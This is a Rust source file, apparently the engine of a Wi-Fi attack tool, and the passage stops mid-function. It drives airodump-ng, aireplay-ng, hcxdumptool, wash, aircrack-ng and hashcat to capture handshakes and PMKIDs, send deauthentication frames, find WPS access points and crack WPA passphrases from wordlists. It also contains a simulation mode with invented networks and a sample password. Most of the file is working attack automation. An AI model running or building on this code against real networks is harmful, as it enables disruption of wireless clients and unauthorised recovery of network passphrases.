//! The engine: everything that touches the radio.
//!
//! `Real` runs the actual tools. `Sim` produces the same shapes with no radio
//! so the flow can be walked on a machine without one; every simulated action
//! says so in the log and on screen.

use std::fs;
use std::io::{BufRead, BufReader};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::mpsc::{channel, Receiver, Sender};
use std::thread;
use std::time::{Duration, Instant};

use crate::attacks::WpsMode;
use crate::capture::Pmf;
use crate::enterprise::{self, Capture};
use crate::model::{Ap, Client, WpsRow};
use crate::parse;

pub enum JobEvent {
    Line(String),
    Done(Result<String, String>),
}

pub struct Job {
    rx: Option<Receiver<JobEvent>>,
    pub lines: Vec<String>,
    pub result: Option<Result<String, String>>,
    pub started: Instant,
}

impl Job {
    pub fn spawn<F>(f: F) -> Job
    where
        F: FnOnce(Sender<JobEvent>) -> Result<String, String> + Send + 'static,
    {
        let (tx, rx) = channel();
        thread::spawn(move || {
            let outcome = f(tx.clone());
            let _ = tx.send(JobEvent::Done(outcome));
        });
        Job { rx: Some(rx), lines: Vec::new(), result: None, started: Instant::now() }
    }

    pub fn poll(&mut self) {
        let mut finished = false;
        if let Some(rx) = self.rx.as_ref() {
            loop {
                match rx.try_recv() {
                    Ok(JobEvent::Line(line)) => {
                        if self.lines.len() < 500 {
                            self.lines.push(line);
                        }
                    }
                    Ok(JobEvent::Done(result)) => {
                        self.result = Some(result);
                        finished = true;
                        break;
                    }
                    Err(_) => break,
                }
            }
        }
        if finished {
            self.rx = None;
        }
    }

    pub fn text(&self) -> String {
        self.lines.join("\n")
    }

    pub fn tail(&self, n: usize) -> Vec<String> {
        let len = self.lines.len();
        self.lines[len.saturating_sub(n)..].to_vec()
    }
}

/// Wait for a child process with a deadline, and kill it rather than hanging
/// forever. This replaces leaning on the external `timeout` binary: the error
/// says what happened in words the app can recognise.
/// How a bounded run ended.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Ran {
    /// The tool exited on its own.
    Exited,
    /// The window closed and the tool was stopped. For hcxdumptool and wash
    /// that is the normal end of collection, not a failure: they never exit on
    /// their own, so reporting the timeout as an error threw away everything
    /// they had collected.
    Window,
}

fn wait_bounded(child: &mut Child, secs: u64) -> Result<Ran, String> {
    let started = Instant::now();
    loop {
        match child.try_wait() {
            Ok(Some(_)) => return Ok(Ran::Exited),
            Ok(None) => {
                if started.elapsed() >= Duration::from_secs(secs) {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Ok(Ran::Window);
                }
                thread::sleep(Duration::from_millis(50));
            }
            Err(e) => return Err(e.to_string()),
        }
    }
}

fn stream(cmd: &mut Command, tx: &Sender<JobEvent>) -> Result<Child, String> {
    cmd.stdout(Stdio::piped()).stderr(Stdio::piped()).stdin(Stdio::null());
    let program = format!("{:?}", cmd.get_program());
    let mut child = cmd.spawn().map_err(|e| format!("could not start {program}: {e}"))?;
    if let Some(out) = child.stdout.take() {
        let tx = tx.clone();
        thread::spawn(move || {
            for line in BufReader::new(out).lines().map_while(Result::ok) {
                let _ = tx.send(JobEvent::Line(line));
            }
        });
    }
    if let Some(err) = child.stderr.take() {
        let tx = tx.clone();
        thread::spawn(move || {
            for line in BufReader::new(err).lines().map_while(Result::ok) {
                let _ = tx.send(JobEvent::Line(line));
            }
        });
    }
    Ok(child)
}

fn csv_path(prefix: &Path) -> PathBuf {
    PathBuf::from(format!("{}-01.csv", prefix.display()))
}

/// The capture's own command line, built in one place so the screen and the
/// report can both show exactly what ran.
fn capture_args(prefix: &Path, channel: u16, iface: &str) -> Vec<String> {
    // No --bssid. airodump-ng writes only the frames that match a filter, so a
    // filter that does not match what the radio sees produces an empty capture
    // from a capture that is running perfectly. Everything on the channel is
    // recorded here, and the BSSID is applied when the file is read, where a
    // mismatch costs a wrong handshake count instead of a silent zero.
    vec![
        "-w".to_string(),
        prefix.display().to_string(),
        "--output-format".to_string(),
        "csv,pcap".to_string(),
        "-c".to_string(),
        channel.to_string(),
        iface.to_string(),
    ]
}

/// Another airodump-ng on the same radio is the one thing that makes a
/// capture record nothing while it stays alive: the second process gets no
/// frames. Our own scan is stopped before this runs, so anything left is
/// either a leftover from the operator's own terminal or a scan that has not
/// died yet.
fn foreign_airodumps(cmdlines: &[(i32, String)], iface: &str) -> Vec<i32> {
    let mut out = Vec::new();
    for (pid, line) in cmdlines {
        if !line.contains("airodump-ng") {
            continue;
        }
        // the interface is the last word of airodump's own command line; a
        // different radio is somebody else's business and is left alone
        if !line.split_whitespace().any(|w| w == iface) {
            continue;
        }
        out.push(*pid);
    }
    out
}

/// Every process on the machine, with its command line, read from /proc.
fn all_cmdlines() -> Vec<(i32, String)> {
    let mut out = Vec::new();
    let Ok(entries) = fs::read_dir("/proc") else { return out };
    for entry in entries.flatten() {
        let name = entry.file_name();
        let Some(pid) = name.to_str().and_then(|n| n.parse::<i32>().ok()) else { continue };
        let Ok(raw) = fs::read(format!("/proc/{pid}/cmdline")) else { continue };
        let line = String::from_utf8_lossy(&raw).replace('\0', " ");
        let line = line.trim().to_string();
        if !line.is_empty() {
            out.push((pid, line));
        }
    }
    out
}

fn cap_path(prefix: &Path) -> PathBuf {
    PathBuf::from(format!("{}-01.cap", prefix.display()))
}

/// The PMKID files for one run.
fn pmkid_paths(folder: &Path, seq: u64) -> (PathBuf, PathBuf) {
    (
        folder.join(format!("pmkid{seq}.pcapng")),
        folder.join(format!("pmkid{seq}.22000")),
    )
}

/// Remove a file a tool is about to write, so that "the file exists" after the
/// run is a fact about this run and not about an earlier one.
fn clear(path: &Path) {
    let _ = fs::remove_file(path);
}

struct ScanProc {
    child: Child,
    prefix: PathBuf,
    log: PathBuf,
    /// The tool's stderr, on its own file. Sharing one file with stdout loses
    /// the message: both handles share a file offset and overwrite each other.
    err: PathBuf,
    /// The interface and the exact command line, so a failure can be diagnosed
    /// from the screen alone.
    iface: String,
    cmdline: String,
}

/// The command as it was run, for the failure message.
fn show_cmd(program: &str, cmd: &Command) -> String {
    let mut out = program.to_string();
    for arg in cmd.get_args() {
        out.push(' ');
        out.push_str(&arg.to_string_lossy());
    }
    out
}

/// Terminal escape sequences out, so an error line can be shown as text.
fn strip_ansi(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            if chars.peek() == Some(&'[') {
                chars.next();
                while let Some(n) = chars.next() {
                    if n.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
            continue;
        }
        out.push(c);
    }
    out
}

/// The last thing the tool actually said, from one file, escapes removed and
/// capped so it fits a footer. None when the file is empty or missing.
fn last_line(path: &Path) -> Option<String> {
    let text = fs::read_to_string(path).ok()?;
    let cleaned = strip_ansi(&text);
    let mut last: Option<String> = None;
    for line in cleaned.split(['\n', '\r']) {
        let t = line.trim();
        if !t.is_empty() {
            last = Some(if t.chars().count() > 220 {
                format!("{}...", t.chars().take(217).collect::<String>())
            } else {
                t.to_string()
            });
        }
    }
    last
}

/// What the tool said when it died. stderr first, because that is where a
/// failure goes; then stdout, because some tools print it there. Never empty:
/// a tool that said nothing gets a sentence that says so.
fn why_it_died(proc: &ScanProc) -> String {
    death_note(&proc.err, &proc.log)
}

fn death_note(err: &Path, log: &Path) -> String {
    if let Some(line) = last_line(err) {
        return line;
    }
    if let Some(line) = last_line(log) {
        return line;
    }
    "it wrote nothing to stderr or stdout".to_string()
}

impl ScanProc {
    fn stop(mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

pub struct Real {
    clients: Vec<Client>,
    scan: Option<ScanProc>,
    capture: Option<ScanProc>,
    last_check: Option<Instant>,
    /// The airodump-ng this engine starts. A test points it at a stub that
    /// writes real frames, so the whole capture path can be exercised with no
    /// radio and no aircrack-ng installed.
    airodump: String,
    /// Same idea for the two other tools the stub tests drive.
    aireplay: String,
    hashcat: String,
    /// The BSSID the running capture is filtering on, for reading its file.
    capture_bssid: String,
    /// Counts scans and captures in this session. airodump-ng writes -02, -03
    /// when a file with its prefix already exists, while every reader here
    /// reads -01: a second scan or capture in one session would read the
    /// previous run's file. A prefix per run keeps -01 this run's own file.
    run_seq: u32,
    handshakes: u32,
    packets: u64,
    wep: Option<WepRun>,
    ent: Option<EntProc>,
    portal: Option<crate::portal::Portal>,
    portal_ap: Option<EntProc>,
}

impl Real {
    pub fn new() -> Self {
        Real {
            clients: Vec::new(),
            scan: None,
            capture: None,
            last_check: None,
            airodump: "airodump-ng".to_string(),
            aireplay: "aireplay-ng".to_string(),
            hashcat: "hashcat".to_string(),
            capture_bssid: String::new(),
            run_seq: 0,
            handshakes: 0,
            packets: 0,
            wep: None,
            ent: None,
            portal: None,
            portal_ap: None,
        }
    }

    #[cfg(test)]
    pub fn set_airodump(&mut self, program: &str) {
        self.airodump = program.to_string();
    }

    #[cfg(test)]
    pub fn set_aireplay(&mut self, program: &str) {
        self.aireplay = program.to_string();
    }

    #[cfg(test)]
    pub fn set_hashcat(&mut self, program: &str) {
        self.hashcat = program.to_string();
    }

    pub fn start_scan(&mut self, iface: &str, channel: Option<u16>, dir: &Path) -> Result<(), String> {
        self.stop_scan();
        let folder = dir.join("scan");
        fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        self.run_seq += 1;
        let prefix = folder.join(format!("scan{}", self.run_seq));
        let log = folder.join("airodump.log");
        let mut cmd = Command::new(&self.airodump);
        // As close to the bare `airodump-ng <iface>` that works on his card as
        // the CSV parse needs: the interface positionally, one write prefix,
        // one output format. No band argument at all, because a 2.4 GHz only
        // card refuses what a dual-band one accepts, and no -i/--write-interval
        // that the bare command does not use.
        cmd.arg("-w").arg(&prefix).args(["--output-format", "csv,pcap"]).arg(iface);
        if let Some(ch) = channel {
            cmd.arg("-c").arg(ch.to_string());
        }
        let err = folder.join("airodump.err");
        let handle = fs::File::create(&log).map_err(|e| e.to_string())?;
        let handle2 = fs::File::create(&err).map_err(|e| e.to_string())?;
        cmd.stdout(Stdio::from(handle)).stderr(Stdio::from(handle2)).stdin(Stdio::null());
        let cmdline = show_cmd("airodump-ng", &cmd);
        let child = cmd.spawn().map_err(|e| format!("could not start airodump-ng: {e}"))?;
        self.scan = Some(ScanProc { child, prefix, log, err, iface: iface.to_string(), cmdline });
        Ok(())
    }

    /// A scan the radio cannot hop out of: one channel, one BSSID. airodump-ng
    /// hops by default, so a station is only in the table during the instant a
    /// hop lands on its access point's channel, and the station table reads
    /// empty for a phone that is plainly connected. This is the pass that makes
    /// "no client visible" mean it.
    pub fn start_scan_target(&mut self, iface: &str, channel: u16, bssid: &str, dir: &Path) -> Result<(), String> {
        self.stop_scan();
        let folder = dir.join("scan");
        fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        self.run_seq += 1;
        let prefix = folder.join(format!("locked{}", self.run_seq));
        let log = folder.join("locked.log");
        let err = folder.join("locked.err");
        let mut cmd = Command::new(&self.airodump);
        cmd.args([
            "-w",
            &prefix.display().to_string(),
            "--output-format",
            "csv,pcap",
            "--bssid",
            bssid,
            "-c",
            &channel.to_string(),
            iface,
        ]);
        let handle = fs::File::create(&log).map_err(|e| e.to_string())?;
        let handle2 = fs::File::create(&err).map_err(|e| e.to_string())?;
        cmd.stdout(Stdio::from(handle)).stderr(Stdio::from(handle2)).stdin(Stdio::null());
        let cmdline = show_cmd("airodump-ng", &cmd);
        let child = cmd.spawn().map_err(|e| format!("could not start airodump-ng: {e}"))?;
        self.scan = Some(ScanProc { child, prefix, log, err, iface: iface.to_string(), cmdline });
        self.clients = Vec::new();
        Ok(())
    }

    pub fn poll_scan(&mut self) -> Vec<Ap> {
        if let Some(proc) = &self.scan {
            if let Ok(text) = fs::read_to_string(csv_path(&proc.prefix)) {
                let (aps, clients) = parse::parse_airodump_csv(&text);
                self.clients = clients;
                return aps;
            }
        }
        Vec::new()
    }

    pub fn clients(&self) -> Vec<Client> {
        self.clients.clone()
    }

    pub fn stop_scan(&mut self) {
        if let Some(proc) = self.scan.take() {
            proc.stop();
        }
    }

    /// Some(why) when airodump-ng has already exited.
    pub fn scan_exit(&mut self) -> Option<String> {
        let proc = self.scan.as_mut()?;
        match proc.child.try_wait() {
            Ok(Some(status)) => {
                Some(format!(
                    "airodump-ng exited ({status}) on {}: {} [ran: {}]",
                    proc.iface,
                    why_it_died(proc),
                    proc.cmdline
                ))
            }
            _ => None,
        }
    }

    pub fn capture_exit(&mut self) -> Option<String> {
        let proc = self.capture.as_mut()?;
        match proc.child.try_wait() {
            Ok(Some(status)) => {
                Some(format!(
                    "airodump-ng capture exited ({status}) on {}: {} [ran: {}]",
                    proc.iface,
                    why_it_died(proc),
                    proc.cmdline
                ))
            }
            _ => None,
        }
    }

    /// Kill any other airodump-ng on this radio, and wait for it to go. The
    /// second process on one interface gets no frames at all, which reads
    /// exactly like a capture that runs and records nothing.
    pub fn free_radio(&self, iface: &str) -> Vec<String> {
        let mut said: Vec<String> = Vec::new();
        let mut pids = foreign_airodumps(&all_cmdlines(), iface);
        if pids.is_empty() {
            return said;
        }
        for (pid, line) in all_cmdlines() {
            if pids.contains(&pid) {
                said.push(format!("stopped airodump-ng {pid} on {iface}: {line}"));
            }
        }
        for pid in pids.drain(..) {
            let _ = Command::new("kill").arg("-TERM").arg(pid.to_string()).output();
        }
        // give the driver a moment to hand the interface back
        for _ in 0..40 {
            if foreign_airodumps(&all_cmdlines(), iface).is_empty() {
                said.push(format!("{iface} is free"));
                return said;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        let left = foreign_airodumps(&all_cmdlines(), iface);
        for pid in left {
            let _ = Command::new("kill").arg("-KILL").arg(pid.to_string()).output();
        }
        said.push(format!("{iface} still had an airodump-ng after 2s; sent SIGKILL"));
        said
    }

    pub fn start_capture(&mut self, iface: &str, bssid: &str, channel: u16, dir: &Path) -> Result<(), String> {
        self.stop_capture();
        // the interface has to be there at this instant: a name from a scan
        // that airmon-ng has since renamed is the classic way a capture
        // starts, runs, and records nothing
        if !Path::new(&format!("/sys/class/net/{iface}")).exists() {
            let now: Vec<String> = crate::probe::interfaces().into_iter().map(|(n, s)| format!("{n} {}", s.label())).collect();
            return Err(format!(
                "{iface} does not exist now, so nothing can be captured on it: the interfaces on this machine are {}",
                if now.is_empty() { "none".to_string() } else { now.join(", ") }
            ));
        }
        let folder = dir.join("captures");
        fs::create_dir_all(&folder)
            .map_err(|e| format!("could not create the capture folder {}: {e}", folder.display()))?;
        if !folder.is_dir() {
            return Err(format!("the capture folder {} is not a directory", folder.display()));
        }
        self.run_seq += 1;
        let prefix = folder.join(format!("handshake{}", self.run_seq));
        let log = folder.join("airodump.log");
        let err = folder.join("airodump.err");
        let mut cmd = Command::new(&self.airodump);
        cmd.args(capture_args(&prefix, channel, iface));
        let handle = fs::File::create(&log)
            .map_err(|e| format!("could not open {}: {e}", log.display()))?;
        let handle2 = fs::File::create(&err)
            .map_err(|e| format!("could not open {}: {e}", err.display()))?;
        cmd.stdout(Stdio::from(handle)).stderr(Stdio::from(handle2)).stdin(Stdio::null());
        let cmdline = show_cmd("airodump-ng", &cmd);
        let child = cmd.spawn().map_err(|e| format!("could not start airodump-ng: {e}"))?;
        self.capture = Some(ScanProc { child, prefix, log, err, iface: iface.to_string(), cmdline });
        self.capture_bssid = bssid.to_string();
        self.handshakes = 0;
        self.packets = 0;
        self.last_check = None;
        Ok(())
    }

    /// The capture file the running capture writes, and the scan file the
    /// running scan writes. The names carry the run number, so a second run in
    /// one session never reads the previous run's file.
    pub fn capture_file(&self) -> Option<PathBuf> {
        self.capture.as_ref().map(|p| cap_path(&p.prefix))
    }

    pub fn scan_file(&self) -> Option<PathBuf> {
        self.scan.as_ref().map(|p| csv_path(&p.prefix))
    }

    /// What the running capture is: its interface, its exact command line, and
    /// the last thing airodump-ng itself said.
    pub fn capture_cmdline(&self) -> Option<String> {
        self.capture.as_ref().map(|p| p.cmdline.clone())
    }

    pub fn capture_iface(&self) -> Option<String> {
        self.capture.as_ref().map(|p| p.iface.clone())
    }

    pub fn capture_words(&self) -> Option<String> {
        self.capture.as_ref().map(|p| death_note(&p.err, &p.log))
    }

    /// (frames in the capture file, handshakes captured). Read from the file
    /// itself, at most every two seconds.
    ///
    /// This used to run aircrack-ng and read its printed "Read N packets" line.
    /// That made the frame count a fact about aircrack-ng rather than about the
    /// capture: with aircrack-ng missing, or printing something this build did
    /// not match, a capture that was recording perfectly well reported zero
    /// frames, and the run said "the adapter was not capturing".
    pub fn poll_capture(&mut self) -> (u64, u32) {
        let due = self.last_check.map(|t| t.elapsed() > Duration::from_secs(2)).unwrap_or(true);
        if due {
            if let Some(proc) = &self.capture {
                self.last_check = Some(Instant::now());
                let path = cap_path(&proc.prefix);
                if path.exists() {
                    if let Ok(found) = crate::capture::captured(&path, &self.capture_bssid) {
                        self.packets = found.frames;
                        self.handshakes = if found.complete { 1 } else { 0 };
                    }
                }
            }
        }
        (self.packets, self.handshakes)
    }

    pub fn stop_capture(&mut self) {
        if let Some(proc) = self.capture.take() {
            proc.stop();
        }
    }

    pub fn deauth(&mut self, iface: &str, bssid: &str, ssid: &str, client: Option<String>, frames: u32) -> Job {
        let args = deauth_args(bssid, ssid, client.as_deref(), frames, iface);
        let mut cmd = Command::new(&self.aireplay);
        // -e essid is not a deauth option: aireplay-ng documents it for fake
        // auth, and the deauth attack takes -a, -c and the general options.
        // --ignore-negative-one keeps the "negative one" channel noise out of
        // the way while the card settles.
        cmd.args(&args);
        let ran = format!("aireplay-ng {}", args.join(" "));
        Job::spawn(move |tx| {
            let mut child = stream(&mut cmd, &tx)?;
            let status = child.wait().map_err(|e| e.to_string())?;
            // aireplay-ng exits 1 without sending when the card is on another
            // channel or the BSSID is not there. Reporting that as success is
            // how a run came to record frames as accepted when none were sent.
            if status.success() {
                Ok(format!("aireplay-ng sent the frames ({status}) [ran: {ran}]"))
            } else {
                Err(format!(
                    "aireplay-ng refused: it exited {status}, so no frames were sent [ran: {ran}]"
                ))
            }
        })
    }

    pub fn pmkid(&mut self, iface: &str, dir: &Path) -> Job {
        let folder = dir.join("captures");
        self.run_seq += 1;
        // the run number is in the name: a second PMKID run in one session used
        // to read the first run's dump, so a network that produced nothing kept
        // reporting the first network's result
        let (dump, hash) = pmkid_paths(&folder, self.run_seq as u64);
        let iface = iface.to_string();
        Job::spawn(move |tx| {
            let _ = fs::create_dir_all(&folder);
            // and anything left at this name from an interrupted run goes, so
            // "the file exists" afterwards means this run wrote it
            clear(&dump);
            clear(&hash);
            let mut dump_cmd = Command::new("hcxdumptool");
            dump_cmd.args(hcxdumptool_args(&iface, &dump));
            let mut child = stream(&mut dump_cmd, &tx)?;
            // hcxdumptool collects until it is stopped: the window closing is
            // the end of the capture, and the file is what it collected
            let _ = wait_bounded(&mut child, 60);
            if !dump.exists() {
                return Err("hcxdumptool wrote nothing in its 60s window".to_string());
            }
            let conv = Command::new("hcxpcapngtool").arg("-o").arg(&hash).arg(&dump).output();
            let out = match conv {
                Ok(out) => out,
                Err(e) => return Err(format!("could not run hcxpcapngtool: {e}")),
            };
            let text = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            for line in text.lines().take(40) {
                let _ = tx.send(JobEvent::Line(line.to_string()));
            }
            // The tool's own count, and then the file itself: the exit status
            // says nothing about whether a usable hash came out.
            let (reported, _eapol) = parse::parse_hcx(&text);
            let body = fs::read_to_string(&hash).unwrap_or_default();
            let verified = parse::parse_pmkid_file(&body);
            if verified == 0 {
                return Err(format!(
                    "no PMKID in {}: hcxpcapngtool reported {reported}, the file has no usable hash line",
                    hash.display()
                ));
            }
            Ok(format!(
                "PMKID verified in the file: {verified} hash line(s) in {} (hcxpcapngtool reported {reported})",
                hash.display()
            ))
        })
    }

    pub fn wps(&self, iface: &str) -> Job {
        let iface = iface.to_string();
        Job::spawn(move |tx| {
            let mut cmd = Command::new("wash");
            cmd.args(["-i", &iface]);
            let mut child = stream(&mut cmd, &tx)?;
            // wash lists what it hears and never exits on its own; the lines it
            // printed are already in the job, so the window closing is the end
            let _ = wait_bounded(&mut child, 25);
            Ok("wash finished its 25s window".to_string())
        })
    }

    pub fn crack(&self, cap: &Path, bssid: &str, list: &Path) -> Job {
        let cap = cap.to_path_buf();
        let mut cmd = Command::new("aircrack-ng");
        cmd.arg("-b").arg(bssid).arg("-w").arg(list).arg(&cap);
        Job::spawn(move |tx| {
            if !cap.exists() {
                return Err(format!("there is no capture file at {} to crack", cap.display()));
            }
            let mut child = stream(&mut cmd, &tx)?;
            let _ = wait_bounded(&mut child, 1800);
            let status = child.wait().map_err(|e| e.to_string())?;
            // aircrack-ng exits 1 when the passphrase is not in the list, which
            // is an answer, not a failure; the job's lines carry the verdict
            Ok(format!("aircrack-ng finished ({status})"))
        })
    }

    /// The wordlist run for a PMKID: hashcat reads the 22000 file, which is
    /// what a PMKID is, and aircrack-ng cannot. The recovered passphrase is
    /// sent as a line in aircrack-ng's own shape, so one parser reads both.
    pub fn crack_hashcat(&self, hash: &Path, list: &Path, dir: &Path) -> Job {
        let hash = hash.to_path_buf();
        let list = list.to_path_buf();
        let pot = dir.join("hashcat.potfile");
        let program = self.hashcat.clone();
        Job::spawn(move |tx| {
            if !hash.exists() {
                return Err(format!("there is no 22000 hash file at {} to crack", hash.display()));
            }
            let mut cmd = Command::new(&program);
            cmd.arg("-m").arg("22000").arg("-a").arg("0")
                .arg("--quiet")
                .arg("--potfile-path").arg(&pot)
                .arg(&hash)
                .arg(&list);
            let mut child = stream(&mut cmd, &tx)?;
            let _ = wait_bounded(&mut child, 1800);
            // hashcat exits 1 when the list is exhausted and 2 on an error; the
            // potfile is the answer either way, so it is what is read
            let pot_text = fs::read_to_string(&pot).unwrap_or_default();
            match passphrase_from_potfile(&pot_text) {
                Some(pw) => {
                    let _ = tx.send(JobEvent::Line(format!("KEY FOUND! [ {pw} ]")));
                    Ok(format!("passphrase recovered with hashcat: {pw}"))
                }
                None => Err("hashcat did not recover the passphrase from the PMKID".to_string()),
            }
        })
    }

    pub fn export_hashcat(&self, cap: &Path, out: &Path) -> Job {
        let cap = cap.to_path_buf();
        let out = out.to_path_buf();
        Job::spawn(move |tx| {
            let mut cmd = Command::new("hcxpcapngtool");
            cmd.arg("-o").arg(&out).arg(&cap);
            // a file from an earlier export must not pass for this one
            clear(&out);
            let mut child = stream(&mut cmd, &tx)?;
            let ran = wait_bounded(&mut child, 120)?;
            let status = child.wait().map_err(|e| e.to_string())?;
            let succeeded = ran == Ran::Exited && status.success();
            export_result(succeeded, out.exists(), &out)
        })
    }
}

pub struct Sim {
    aps: Vec<Ap>,
    clients: Vec<Client>,
    deauth_at: Option<Instant>,
    pmf_on_bssid: String,
    scan_start: Option<Instant>,
    capture_start: Option<Instant>,
    packets: u64,
    handshakes: u32,
    pub password: String,
    wep_start: Option<Instant>,
    wep_key: Option<String>,
    wep_done: bool,
    ent_start: Option<Instant>,
    portal_start: Option<Instant>,
}

impl Sim {
    pub fn new() -> Self {
        let ap = |bssid: &str, ssid: &str, ch: u16, privacy: &str, cipher: &str, auth: &str, signal: i32, clients: usize| Ap {
            bssid: bssid.to_string(),
            ssid: ssid.to_string(),
            channel: ch,
            privacy: privacy.to_string(),
            cipher: cipher.to_string(),
            auth: auth.to_string(),
            signal,
            clients,
            pmf: Pmf::Unknown,
            rsn: crate::capture::Rsn::default(),
        };
        Sim {
            aps: vec![
                ap("5C:A6:E6:1B:22:0A", "Ahmed_Home", 6, "WPA2", "CCMP", "PSK", -42, 3),
                ap("D8:32:14:AA:BB:CC", "WE_A1B2C3", 11, "WPA2", "CCMP", "PSK", -58, 1),
                ap("A0:BD:1D:4F:21:9E", "Vodafone-4F21", 1, "WPA2 WPA3", "CCMP", "SAE PSK", -66, 0),
                ap("3C:37:12:9C:7D:44", "Orange-9C7D", 9, "WPA2", "CCMP", "PSK", -71, 2),
                ap("00:1D:AA:2F:8A:11", "TE-Data_2F8A", 3, "WEP", "", "", -77, 0),
                ap("F8:1A:67:5E:10:33", "Etisalat-5E10", 13, "WPA2", "CCMP", "PSK", -80, 0),
                ap("84:16:F9:33:07:2B", "Cafe_Nile_Free", 6, "OPN", "", "", -83, 4),
                ap("9C:5C:8E:71:44:12", "Ahmed-iPhone", 44, "WPA2", "CCMP", "PSK", -70, 1),
                ap("B4:0F:3B:71:9C:02", "Ahmed_Home", 1, "OPN", "", "", -74, 0),
                ap("9C:5C:8E:71:44:99", "Ahmed_H0me", 6, "WPA2", "CCMP", "PSK", -79, 0),
            ],
            clients: vec![
                Client { mac: "F0:18:98:11:22:33".into(), bssid: "5C:A6:E6:1B:22:0A".into(), frames: 412 },
                Client { mac: "F0:18:98:11:22:44".into(), bssid: "5C:A6:E6:1B:22:0A".into(), frames: 37 },
                Client { mac: "7C:D9:5C:AA:01:02".into(), bssid: "D8:32:14:AA:BB:CC".into(), frames: 88 },
                Client { mac: "3C:2E:FF:04:05:06".into(), bssid: "3C:37:12:9C:7D:44".into(), frames: 21 },
            ],
            deauth_at: None,
            pmf_on_bssid: "A0:BD:1D:4F:21:9E".to_string(),
            scan_start: None,
            capture_start: None,
            packets: 0,
            handshakes: 0,
            password: "Ahmed2024".to_string(),
            wep_start: None,
            wep_key: None,
            wep_done: false,
            ent_start: None,
            portal_start: None,
        }
    }

    pub fn start_scan(&mut self, _iface: &str, _channel: Option<u16>, _dir: &Path) -> Result<(), String> {
        for (i, ap) in self.aps.iter_mut().enumerate() {
            ap.pmf = if i == 2 { Pmf::On } else { Pmf::Off };
            let plain = ap.privacy.eq_ignore_ascii_case("OPN") || ap.privacy.eq_ignore_ascii_case("WEP");
            ap.rsn = if plain {
                crate::capture::Rsn::default()
            } else if i == 2 {
                crate::capture::Rsn { sae: true, psk: true, mfpc: true, mfpr: true, ..Default::default() }
            } else {
                crate::capture::Rsn {
                    psk: true,
                    mfpc: ap.pmf == Pmf::On,
                    mfpr: ap.pmf == Pmf::On,
                    ..Default::default()
                }
            };
        }
        self.scan_start = Some(Instant::now());
        Ok(())
    }

    pub fn clients(&self) -> Vec<Client> {
        self.clients.clone()
    }

    pub fn poll_scan(&mut self) -> Vec<Ap> {
        match self.scan_start {
            Some(start) => {
                let elapsed = start.elapsed().as_secs_f32();
                let shown = if elapsed < 0.6 {
                    2
                } else if elapsed < 1.5 {
                    5
                } else {
                    self.aps.len()
                };
                self.aps[..shown].to_vec()
            }
            None => Vec::new(),
        }
    }

    pub fn stop_scan(&mut self) {
        self.scan_start = None;
    }

    pub fn start_capture(&mut self, _iface: &str, _bssid: &str, _channel: u16, _dir: &Path) -> Result<(), String> {
        self.capture_start = Some(Instant::now());
        self.packets = 0;
        self.handshakes = 0;
        Ok(())
    }

    pub fn poll_capture(&mut self) -> (u64, u32) {
        if let Some(start) = self.capture_start {
            let elapsed = start.elapsed().as_secs_f32();
            self.packets = (elapsed * 140.0) as u64;
            let natural = elapsed > 40.0;
            let after_deauth = self.deauth_at.map(|t| t.elapsed().as_secs_f32() > 2.5).unwrap_or(false);
            self.handshakes = if natural || after_deauth { 1 } else { 0 };
        }
        (self.packets, self.handshakes)
    }

    pub fn stop_capture(&mut self) {
        self.capture_start = None;
    }

    pub fn deauth(&mut self, _iface: &str, bssid: &str, _ssid: &str, _client: Option<String>, frames: u32) -> Job {
        let ignored = bssid == self.pmf_on_bssid;
        if !ignored {
            self.deauth_at = Some(Instant::now());
        }
        Job::spawn(move |tx| {
            for i in 1..=frames {
                let _ = tx.send(JobEvent::Line(format!(
                    "Sending {frames} directed DeAuth (code 7). STMAC: [F0:18:98:11:22:33] [{i}| 0 ACKs]"
                )));
                thread::sleep(Duration::from_millis(12));
            }
            if ignored {
                Ok(format!("{frames} frames sent, ignored by the AP (PMF on, simulated)"))
            } else {
                Ok(format!("{frames} frames sent (simulated)"))
            }
        })
    }

    pub fn pmkid(&self, _iface: &str, _dir: &Path) -> Job {
        Job::spawn(move |tx| {
            for step in ["listening on channel 6", "EAPOL from F0:18:98:11:22:33", "PMKID from 5C:A6:E6:1B:22:0A"] {
                let _ = tx.send(JobEvent::Line(step.to_string()));
                thread::sleep(Duration::from_millis(900));
            }
            Ok("PMKID verified in the file: 1 hash line(s) (simulated, nothing written)".to_string())
        })
    }

    pub fn wps(&self, _iface: &str) -> Job {
        Job::spawn(move |tx| {
            thread::sleep(Duration::from_millis(900));
            let _ = tx.send(JobEvent::Line(
                "5C:A6:E6:1B:22:0A    6  -42  2.0  No   Atheros   Ahmed_Home".to_string(),
            ));
            let _ = tx.send(JobEvent::Line(
                "D8:32:14:AA:BB:CC   11  -58  1.0  Yes  Realtek   WE_A1B2C3".to_string(),
            ));
            Ok("2 WPS access points (simulated)".to_string())
        })
    }

    pub fn crack(&self, _cap: &Path, _bssid: &str, list: &Path) -> Job {
        let list = list.to_path_buf();
        let password = self.password.clone();
        Job::spawn(move |tx| {
            let total = crate::wordlist::count_lines(&list).max(1);
            let mut hit = None;
            if let Ok(file) = fs::File::open(&list) {
                for line in BufReader::new(file).lines().map_while(Result::ok) {
                    if line.trim() == password {
                        hit = Some(line.trim().to_string());
                        break;
                    }
                }
            }
            let steps = 40;
            for i in 1..=steps {
                let tested = (total as f64 * i as f64 / steps as f64) as u64;
                let _ = tx.send(JobEvent::Line(format!(
                    "    {tested}/{total} keys tested (10000.00 k/s)"
                )));
                thread::sleep(Duration::from_millis(70));
            }
            match hit {
                Some(p) => Ok(format!("KEY FOUND! [ {p} ]")),
                None => Ok("Passphrase not in dictionary".to_string()),
            }
        })
    }

    pub fn export_hashcat(&self, _cap: &Path, out: &Path) -> Job {
        let out = out.to_path_buf();
        Job::spawn(move |tx| {
            let _ = tx.send(JobEvent::Line("hcxpcapngtool: simulated session".to_string()));
